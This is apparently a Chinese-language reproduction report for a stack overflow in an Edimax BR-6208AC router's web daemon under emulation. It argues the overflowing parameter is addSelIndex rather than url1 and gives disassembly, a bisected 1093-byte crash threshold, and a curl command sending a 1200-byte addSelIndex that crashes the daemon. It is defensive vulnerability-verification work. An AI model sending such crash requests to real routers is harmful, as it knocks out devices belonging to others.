# CVE-2026-147360 — EDIMAX BR-6208AC v1.32 复现

镜像 `yixuan/edimax-br6208ac:1.32`，固件 `BR-6208AC_1.32.zip`
（sha256 `9ef1c563…32cd`），`bin/webs` 是厂商原件
（Boa 0.94.14rc21，MIPS-I **大端**，816,568 字节），qemu-user 下执行，二进制未改。

记录：VulDB VDB-452106 / submit 1096799，CWE-121，CVSS4 9.4 / CVSS3.1 9.9。
记录说：`/goform/formDNSProxyrules` 的 **`url1`** 造成栈溢出。

## 结论

**漏洞存在，可达，能稳定打崩 webs。但记录点名的参数不对。**

在 `formDNSProxyrules` 里，无界栈拷贝的源参数是 **`addSelIndex`**，不是 `url1`。
`url1` 有明确的长度门控，405 次请求、最长 4000 字节，daemon 一次都没死。

先说这个，因为按记录去测 `url1` 会得到"漏洞不存在"的错误结论 —— 我一开始就差点这么写。

| | |
|---|---|
| 函数 | `formDNSProxyrules` @ `0x46e268`，栈帧 `0x4a8` |
| 真实溢出参数 | **`addSelIndex`**（`websGetVar` @ `0x46e2d0`） |
| 记录所称参数 | `url1` —— **实测不溢出** |
| 实测崩溃阈值 | **1093 字节**（新容器逐次二分） |
| 崩溃类型 | SIGSEGV，core 落盘，supervisor 重启 |
| 代码执行 | **未实现，不声称** |

---

## 1. 为什么 `url1` 不是溢出点

静态上只有一处 `websGetVar("url1")`（`0x46e3c0`），紧接着：

```
0x46e534   sltiu v0, v0, 0x32     ; strlen(url1) < 50
0x46e53c   beqz  v0, 0x46e718     ; 不满足 -> 直接跳错误页
0x46e548   strcpy a0(s4), a1(s3)  ; s4 = sp+0x74
```

`sp+0x74` 到保存的 `ra`（`sp+0x4a4`）之间有 **1072 字节**，而这条路最多只放 49 字节。
这条 `strcpy` 结构上不可能溢出。

真正让 `url1` 报错的是 apmib 槽位：

```
url1 ≤ 149 字节  -> HTTP 200，96 字节重定向页（成功）
url1 ≥ 150 字节  -> HTTP 200，794 字节 "MIB_HTTP_PROXY_URL1 error!!"
```

149 是 apmib 配置项长度，**不是栈长度**。把它误当成栈边界就会得出错误结论。

实测覆盖 `url1` 的全部 6 个入口，各 4000 字节，daemon 全部存活：

```
/goform/formDNSProxyrules     goform/formWanTcpipSetup (dip/sip/ppp)
/goform/formPPTPSetup         /goform/formL2TPSetup
```

## 2. 真正的溢出点

同一个函数里，`addSelIndex` 被逐字节拷进栈，无上界：

```
0x46e5a8   addiu s6, sp, 0x18      ; 基址
0x46e5b0   move  s4, zero          ; 字节计数
0x46e5c0   addiu s5, sp, 0x24
0x46e614   addu  a0, s6, s4        ; a0 = sp+0x18+s4
0x46e628   addiu s4, s4, 1         ; 每字节 +1，无检查
0x46e5d4   sb    v0, 0xc(a0)       ; 写入 sp+0x24+s4
```

同一个循环里还有第二个无界写，每个逗号写 4 字节：

```
0x46e5f8   sw    v0, 0x2bc(v1)     ; v1 = sp+0x18+4*s1 -> sp+0x2d4+4*ncomma
```

保存寄存器就在上方：

```
sp+0x480 s0   sp+0x484 s1   sp+0x488 s2
sp+0x4a0 fp   sp+0x4a4 ra
```

从 `sp+0x24` 起每字节前进一格，**1093 字节**时越过第一个可破坏的保存寄存器，daemon 当场 SIGSEGV。

阈值是二分出来的，每个探针都换新容器（旧容器有残留状态会污染结果）：

```
probe  950  survived=True
probe 1125  survived=False
probe 1038  survived=True
probe 1082  survived=True
probe 1104  survived=False
probe 1093  survived=False   <- 首个崩溃点
probe 1088  survived=True
probe 1091  survived=True
probe 1092  survived=True
```

## 3. 可达性

POST 直接到 `/goform/formDNSProxyrules`，不带任何前置步骤：

```
curl -X POST http://<target>/goform/formDNSProxyrules \
  --data "addSelIndex=$(python3 -c 'print("Z"*1200)')&addProxyrules=Add&url1=ex.com"
```

响应无内容（连接被断开），容器日志：

```
caught SIGSEGV, dumping core in /tmp
[entrypoint] webs exited (rc=134), restarting in 3s (restart #1)
```

core 文件确认不是正常退出：`/fw/var/core.N` 与 `qemu_webs_*.core` 均生成。

## 4. 认证：**未评估**

这点必须写明。本仿真里认证代码不执行：

```
admin:1234     -> 200
admin:wrongpw  -> 200
nouser:x       -> 200      (用户不存在也是 200)
无 Authorization 头 -> 200
```

`boa.conf` 里确实有 `Auth / /etc/boa/boa.passwd`，但错误密码和不存在的用户都放行，
说明认证分支根本没跑。所以"没头也 200"既可能是"不需要认证"，也可能是"认证坏了"，
**无法区分**。

因此：不声明"未认证可打崩"，也不反驳记录的 PR:L。这一点与上一轮 BR-6288ACL 的结论一致。

## 5. 未验证 / 不声称

- **代码执行**：覆盖确实到达保存的 `ra`，但我没有把 PC 重定向到可控地址。
  不放 exploit，不写 RCE。这一条是本次工作**没有**做到的。
- **真机**：只有 qemu-user 仿真。qemu 的栈布局、对齐可能与真机不同，阈值 1093 是仿真值。
- **1.03 版本**：记录同时列了 1.03 和 1.32。**1.03 没拿到** ——
  试过的下载 URL 全部 404。所以"1.03 是否用 `url1`"无从判断。
  记录写 `url1` 有可能描述的是 1.03；我没有证据，不猜。
- **认证**：见 §4。

## 6. 我踩的坑（保留，因为会误导复现者）

1. **`url1` 分支需要特定状态才进入。** 冷容器单发长 `url1` 根本走不到那段代码，
   日志里连 `Proxy url:` 都没有。我一度据此认为"分支不可达"。
   实际是分支里有 `apmib_set` 前置成功条件，容器状态不同则路径不同。
   **在没确认分支真的进入之前，任何"不崩"的结论都不成立。**
2. **存活探测用错页面。** 我先用 `/index.asp` 探测存活，该页返回 401，
   于是健康容器被误判为已死，一整轮扫描结果全废。改用 `/inter_dnsproxy.asp`。
3. **容器复用污染阈值。** 同一容器连测长度，前一次写入的规则会改变后续分支。
   所有阈值测量改为每次新容器。
4. **`/tmp` 是指向 `/var` 的符号链接。** 运行时文件要建在 `/fw/var/` 下，
   写 `/fw/tmp/x` 会跟随符号链接跑到容器真 `/tmp`。

## 7. 环境前提（缺了就跑不起来）

- `webs` 对 `/tmp/show_reboot_info`、`/tmp/auto_refresh_nbtscan` 做 `fopen()`
  **不判空**，冷容器没有这两个文件 → 所有配置页 NULL+0x34 崩溃。
  按 `bin/init.sh:986` / `:1341` 建出（本镜像 `entrypoint.sh` 已自动创建）。
- `/dev/mtdblock0` 必须在 `0x6000` 处有 `"H601"` + 长度的头。
  `apmib_init()` 读不到就失败，之后每次 `apmib_get()` 返回 NULL 并被解引用，
  webs 服务一个请求就死。本镜像把厂商 `etc/config.bin` 铺到该偏移。

## 8. 复现

```sh
./run-one.sh CVE-2026-147360
```

或者手动：

```sh
docker run -d --name br6208 -p 8614:80 yixuan/edimax-br6208ac:1.32
python3 poc/CVE-2026-147360.py -t 127.0.0.1:8614 -c br6208
( cd cves/CVE-2026-147360 && sha256sum -c SHA256SUMS )   # ← 必须在目录内
```

`SHA256SUMS` 里写的是裸文件名，**必须在它所在目录里跑**。在项目根目录执行
`sha256sum -c cves/CVE-2026-147360/SHA256SUMS` 会报 `No such file or directory`，
那不是文件坏了，是路径解析方式不对。`evidence/*.pcap.sha256` 同理，要在
`evidence/` 里跑。

PoC 判定 8 项，含两条 `url1` 反向对照（证明记录点名的参数不崩），
一条 `addSelIndex` 正控，以及 core 与 SIGSEGV 日志两条证据项。

## 9. 产物

```
poc/CVE-2026-147360.py                 独立 PoC
cves/CVE-2026-147360/poc.log           运行记录（含 CASE_RESULT）
cves/CVE-2026-147360/transcript.txt    固件/镜像身份 + 崩溃现场
cves/CVE-2026-147360/SHA256SUMS        校验（在该目录内跑 sha256sum -c）
evidence/CVE-2026-147360.pcap          该端点的完整抓包（95 包）
evidence/CVE-2026-147360.pcap.sha256   抓包校验（在 evidence/ 内跑）
docker/                                Dockerfile + entrypoint（yixuan/*, 版本 tag）
```

同函数的另一条记录 CVE-2026-147359：见 `REPORT-BATCH.md` 与
`poc/CVE-2026-147359.py`，结论是记录点名的 `deleteSelProxyrules` **不溢出**。
